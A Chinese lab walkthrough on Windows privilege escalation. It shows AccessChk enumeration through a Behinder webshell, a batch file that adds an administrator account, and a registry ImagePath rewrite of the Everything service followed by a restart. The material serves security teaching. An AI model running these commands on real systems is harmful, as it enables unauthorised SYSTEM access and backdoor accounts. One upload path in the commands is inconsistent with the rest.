---
title: "利用 Windows 系统配置错误进行提权"
date: 2026-09-03T09:00:00+08:00
categories: ["渗透测试"]
tags: ["渗透测试", "提权"]
description: "通过使用AccessChk检测工具搜集系统的配置信息，发现存在弱注册表权限和弱服务权限对其进行利用并成功提权，了解并掌握弱注册表权限和弱服务权限的原理。"
---

## 【实验目的】

通过使用AccessChk检测工具搜集系统的配置信息，发现存在弱注册表权限和弱服务权限对其进行利用并成功提权，了解并掌握弱注册表权限和弱服务权限的原理。

## 【知识点】

注册表，弱权限，服务，AccessChk

## 【实验原理】

弱服务权限：由SYSTEM创建的服务存在弱权限，会导致提权。如果低权限用户可以修改服务配置，也就是，修改 binPath 为一个恶意二进制文件并重启该服务，那么，恶意二进制文件就将以SYSTEM权限被执行。

弱注册表权限：在Windows中，每一个服务都有一个注册键，而且这些注册键位于`HKLM\SYSTEM\CurrentControlSet\Services\<service_name>`，如果**Authenticated Users**或**NT AUTHORITY\INTERACTIVE**有任一服务的完全控制权，那么你就可以换掉要该service要运行的二进制文件。

为了确保其创建的环境是安全的，Windows 管理员通常需要了解特定用户或组对哪此类型的资源具有访问权限，资源包括文件、目录、注册表项、全局对象和 Windows 服务等。AccessChk 能够以直观的界面和输出快速检测此类问题。

| 参数   | 说明                                                         |
| ------ | ------------------------------------------------------------ |
| **-a** | 名称是 Windows 帐户权限。 指定 `"*"` 为名称以显示分配给用户的所有权限。 请注意，指定特定权限时，仅显示直接分配给此权限的组和帐户。 |
| **-c** | 名称是 Windows 服务，例如 `ssdpsrv`。 指定 `"*"` 作为名称，以显示所有服务和 `scmanager`，检查服务控制管理器的安全性。 |
| **-d** | 仅进程目录或顶级键                                           |
| **-e** | 令显示明确设置的完整性级别（Windows Vista 以及更高级别）     |
| **-f** | 如果遵循 `-p`，则显示包括组和权限在内的进程令牌完整信息。 否则是由逗号分隔的帐户列表，用于从输出进行筛选。 |
| **-h** | 名称是文件或打印机共享。 将 `"*"` 指定为显示所有共享的名称。 |
| **-i** | 转储完整访问控制列表时，忽略仅具有继承的 ACE 的对象。        |
| **-k** | 名称是注册表项，例如 `hklm\software`                         |
| **-l** | 显示完整的安全描述符。 添加 `-i` 以忽略继承的 ACE。          |
| **-n** | 仅显示没有访问权限的对象                                     |
| **-o** | 名称是对象管理器命名空间中的对象（默认为根）。 若要查看目录中的内容，请指定以斜杠为结尾的名称，或添加 `-s`。 添加 `-t` 和对象类型（如部分），以便仅查看特定类型的对象。 |
| **-p** | 名称是进程名称或 PID，例如 `cmd.exe`（将 `"*"` 指定为显示所有进程的名称）。 添加 `-f` 以显示包括组和权限在内的进程令牌完整信息。 添加 `-t` 以显示线程。 |
| **-q** | 省略横幅                                                     |
| **-r** | 仅显示具有访问权限的对象                                     |
| **-s** | Recurse                                                      |
| **-t** | 对象类型筛选器，例如 `"section"`                             |
| **-u** | 禁止显示错误                                                 |
| **-v** | 详细（包括 Windows Vista 完整性级别）                        |
| **-w** | 仅显示具有写入权限的对象                                     |

## 【软件工具】

- 服务器：Windows Server 2008 1台；防火墙 1台；Kali Linux台；Windows 10 1台；
- 交换机/路由：路由器 1台；
- 软件：冰蝎；AccessChk；

## 【实验拓扑】

![利用 Windows 系统配置错误进行提权：【实验拓扑】 配图 1](/images/security/sec-5c21af0da605.webp)

## 【实验预期】

1.系统配置信息搜集AccessChk检测出弱注册表和弱服务权限

2.利用弱注册表和弱服务权限进行提权

## 【实验步骤】

### 1.系统配置信息搜集

#### （1）登录攻击机2-Windows

#### （2）系统配置信息搜集

登录实验拓扑图左下方的【攻击机2-Windows】，选择并打开虚拟机桌面【工具】目录下的【Behinder.bat】冰蝎程序，如下图所示。

![利用 Windows 系统配置错误进行提权：（2）系统配置信息搜集 配图 2](/images/security/sec-b43bae5f780e.webp)

进入冰蝎工具窗口后，双击点击已创建好的Shell链接，如下图所示，

![利用 Windows 系统配置错误进行提权：（2）系统配置信息搜集 配图 3](/images/security/sec-ed2fb358ec9f.webp)

连接成功后，工具跳转至【环境变量】模块内容，如下图所示。

![利用 Windows 系统配置错误进行提权：（2）系统配置信息搜集 配图 4](/images/security/sec-008755ee6606.webp)

本实验操作依靠目标服务器应用服务错误配置进行提权，因此首先需要对目标服务器应用服务错误配置进行查询，渗透测试人员可借助accesschk64.exe。点击【文件管理】按钮，切换至文件管理模块，再次点击文件管理窗口右上方的【打开路径】按钮，进入文件管理器界面，如下图所示。

![利用 Windows 系统配置错误进行提权：（2）系统配置信息搜集 配图 5](/images/security/sec-c82059aae56f.webp)

选择并上传所需的accesschk64.exe工具。在用于Shell连接的木马文件存储路径下右键单击空白区域，在所弹出的快捷菜单中选择【上传】选项，如下图所示。

![利用 Windows 系统配置错误进行提权：（2）系统配置信息搜集 配图 6](/images/security/sec-b94a60b06d38.webp)

弹出窗口选择需要上传桌面的【工具】文件夹的accesschk64.exe文件，单击【打开】按钮，如下图所示。

![利用 Windows 系统配置错误进行提权：（2）系统配置信息搜集 配图 7](/images/security/sec-92c6eaf035c7.webp)

上传完成后，目标路径下即可查看到accesschk64.exe文件，如下图所示。

![利用 Windows 系统配置错误进行提权：（2）系统配置信息搜集 配图 8](/images/security/sec-fc4f2f0e9db4.webp)

单击【命令执行】选项卡，进入命令执行窗口，并在下方终端中输入以下按回车，使用accesschk程序检测everyone用户拥有windows运行服务的权限，如下图所示。

```
D:\phpStudy4IIS\WWW\uploads\soft\231009\accesschk64.exe /accepteula everyone -cquv *
```

![利用 Windows 系统配置错误进行提权：（2）系统配置信息搜集 配图 9](/images/security/sec-1fc473e6124b.webp)

> 注：accesschk使用的参数解释如下：
>
> /accepteula=自动接受许可协议
>
> -c=显示windows服务
>
> -q=省略横幅
>
> -u=忽略错误
>
> -v=详细信息

发现everyone用户拥有Everything的启动、停止、暂停权限，如下图所示。

![利用 Windows 系统配置错误进行提权：（2）系统配置信息搜集 配图 10](/images/security/sec-cc10e4b7469c.webp)

执行下述所给出命令，查看Everything服务详细配置，可发现该服务运行权限为【LocalSystem】，即Everything启动权限为SYSTEM，如下图所示。

```
sc qc Everything
```

![利用 Windows 系统配置错误进行提权：（2）系统配置信息搜集 配图 11](/images/security/sec-a55695d41c3f.webp)

输入以下命令并按回车，检测注册表哪些键值是否拥有everyone用户权限，可以发现`HKLM\SYSTEM\ControlSet001\Services\Everything`拥有everyone用户读写权限，如下图所示。

```
D:\phpStudy4IIS\WWW\uploads\soft\231009\accesschk64.exe /accepteula everyone -uvwqk HKLM\SYSTEM\ControlSet001\Services\
```

![利用 Windows 系统配置错误进行提权：（2）系统配置信息搜集 配图 12](/images/security/sec-14ea8d18a954.webp)

> 注：accesschk使用的参数解释如下：
>
> /accepteula=自动接受许可协议
>
> -u=忽略错误
>
> -v=详细信息
>
> -w=显示具有写入权限的对象
>
> -q=省略横幅
>
> -k=指定注册表项

### 2.利用系统配置错误进行提权

#### （1）制作添加管理员用户的bat

在桌面新建文本文档，复制以下DOS命令并保存为【shell.bat】，添加用户名为【hacker】密码为【Admin@123.】，hacker用户为administrators用户组，

```
@echo off
net user hacker Admin@123. /add & net localgroup administrators hacker /add
exit
```

![利用 Windows 系统配置错误进行提权：（1）制作添加管理员用户的bat 配图 13](/images/security/sec-3a503787126c.webp)

再次单击【文件管理】选项，右键下图空白区域，弹出菜单后选择【上传】选项，如下图所示。

![利用 Windows 系统配置错误进行提权：（1）制作添加管理员用户的bat 配图 14](/images/security/sec-0c65d0eedcb9.webp)

弹出窗口选择需要上传桌面的shell.bat文件，单击【打开】按钮，如下图所示。

![利用 Windows 系统配置错误进行提权：（1）制作添加管理员用户的bat 配图 15](/images/security/sec-5242b3376173.webp)

上传完成在该路径下出现shell.bat程序，如下图所示。

![利用 Windows 系统配置错误进行提权：（1）制作添加管理员用户的bat 配图 16](/images/security/sec-d5cea47d5da0.webp)

#### （2）修改注册表对应的键值

单击【命令执行】选项卡，输入以下命令并按回车，查询`HKLM\SYSTEM\ControlSet001\Services\Everything`对应的键值，只需修改【ImagePath】对应的值，如下图所示。

```
reg query HKLM\SYSTEM\ControlSet001\Services\Everything
```

![利用 Windows 系统配置错误进行提权：（2）修改注册表对应的键值 配图 17](/images/security/sec-a7ea1dcf54f2.webp)

输入以下命令并按回车，`HKLM\SYSTEM\ControlSet001\Services\Everything`的【ImagePath】键值为【D:\phpStudy4IIS\WWW\uploads\soft\231009\shell.bat】，修改Everything服务注册表的【ImagePath】所对应键值信息，其键值类型依然使用“REG_EXPAND_SZ”。操作完成后显示【操作成功完成】，如下图所示。

```
reg add HKEY_LOCAL_MACHINE\SYSTEM\ControlSet001\Services\Everything /v ImagePath /t REG_EXPAND_SZ /d  D:\phpStudy4IIS\WWW\uploads\soft\231229\shell.bat /f
```

![利用 Windows 系统配置错误进行提权：（2）修改注册表对应的键值 配图 18](/images/security/sec-6b2afa7d36b4.webp)

再次进行查询`HKLM\SYSTEM\ControlSet001\Services\Everything`的【ImagePath】键值，确认是否修改成功，已成功替换为自定义的文件，如下图所示。

```
reg query HKLM\SYSTEM\ControlSet001\Services\Everything
```

![利用 Windows 系统配置错误进行提权：（2）修改注册表对应的键值 配图 19](/images/security/sec-7ae59a109fa5.webp)

#### （3）重启Everything成功提权

输入以下命令并按回车，查询当前用户分别为Administrator、Guest、test三个用户，如下图所示。

```
net user
```

![利用 Windows 系统配置错误进行提权：（3）重启Everything成功提权 配图 20](/images/security/sec-c88cf4a27e73.webp)

输入以下命令，重启Everything服务，如下图所示。

```
sc stop Everything
sc start Everything
```

![利用 Windows 系统配置错误进行提权：（3）重启Everything成功提权 配图 21](/images/security/sec-93ace0c25590.webp)

再次输入以下命令并按回车，查询当前用户分别为Administrator、Guest、test、hacker四个用户，多出了一个hacker，表示已成功利用系统错误配置进行提权，如下图所示。

```
net user
```

![利用 Windows 系统配置错误进行提权：（3）重启Everything成功提权 配图 22](/images/security/sec-632bd08fb80d.webp)

## 【实验结论】

通过上述实验操作，使用AccessChk检测工具搜集系统的配置信息，发现存在弱注册表权限和弱服务权限对其进行利用并成功提权，了解并掌握弱注册表权限和弱服务权限的原理，符号实验预期。
